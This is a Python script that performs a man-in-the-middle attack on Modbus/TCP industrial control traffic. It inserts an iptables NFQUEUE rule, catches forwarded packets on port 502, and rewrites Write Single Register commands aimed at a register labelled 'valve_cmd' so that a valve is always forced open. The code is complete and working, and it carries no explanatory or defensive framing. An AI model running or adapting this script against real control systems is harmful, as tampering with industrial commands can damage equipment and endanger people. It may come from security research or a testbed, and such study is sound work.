import signal
import struct
import subprocess
import sys
from netfilterqueue import NetfilterQueue
from scapy.all import IP, TCP, Raw

QUEUE_NUM = 1
IPTABLES_RULE = [
    "FORWARD",
    "-p", "tcp",
    "--dport", "502",
    "-j", "NFQUEUE",
    "--queue-num", str(QUEUE_NUM),
]

TARGET_FC = 6          # Modbus FC6: Write Single Register
TARGET_REG = 1         # HR[1]: valve_cmd
FORCED_VALUE = 1       # Force valve open

_rule_added = False
_nfqueue = None


def add_iptables_rule():
    global _rule_added
    subprocess.run(["iptables", "-I"] + IPTABLES_RULE, check=True)
    _rule_added = True


def remove_iptables_rule():
    global _rule_added
    if _rule_added:
        subprocess.run(["iptables", "-D"] + IPTABLES_RULE, check=False)
        _rule_added = False


def process_packet(pkt):
    try:
        ip = IP(pkt.get_payload())
        if ip.haslayer(TCP) and ip.haslayer(Raw):
            payload = bytearray(ip[Raw].load)
            # Modbus/TCP: 7-byte MBAP header + 5-byte FC6 PDU = 12 bytes
            # Index 7: Function Code, 8-9: Register Address, 10-11: Register Value
            if len(payload) >= 12 and payload[7] == TARGET_FC:
                reg_addr, old_val = struct.unpack(">HH", payload[8:12])
                if reg_addr == TARGET_REG and old_val != FORCED_VALUE:
                    payload[10:12] = struct.pack(">H", FORCED_VALUE)
                    ip[Raw].load = bytes(payload)
                    del ip.len
                    del ip.chksum
                    del ip[TCP].chksum
                    pkt.set_payload(bytes(ip))
                    print(f"[mitm] valve_cmd {old_val} -> {FORCED_VALUE}", flush=True)
    except Exception:
        pass
    finally:
        pkt.accept()


def handle_signal(signum, frame):
    raise KeyboardInterrupt


def main():
    global _nfqueue
    signal.signal(signal.SIGINT, handle_signal)
    signal.signal(signal.SIGTERM, handle_signal)

    add_iptables_rule()
    _nfqueue = NetfilterQueue()
    _nfqueue.bind(QUEUE_NUM, process_packet)
    print(f"[mitm] Listening on NFQUEUE {QUEUE_NUM} (tcp dport 502)...", flush=True)

    try:
        _nfqueue.run()
    except KeyboardInterrupt:
        pass
    finally:
        if _nfqueue is not None:
            _nfqueue.unbind()
        remove_iptables_rule()
        print("[mitm] Stopped and removed iptables rule.", flush=True)


if __name__ == "__main__":
    main()
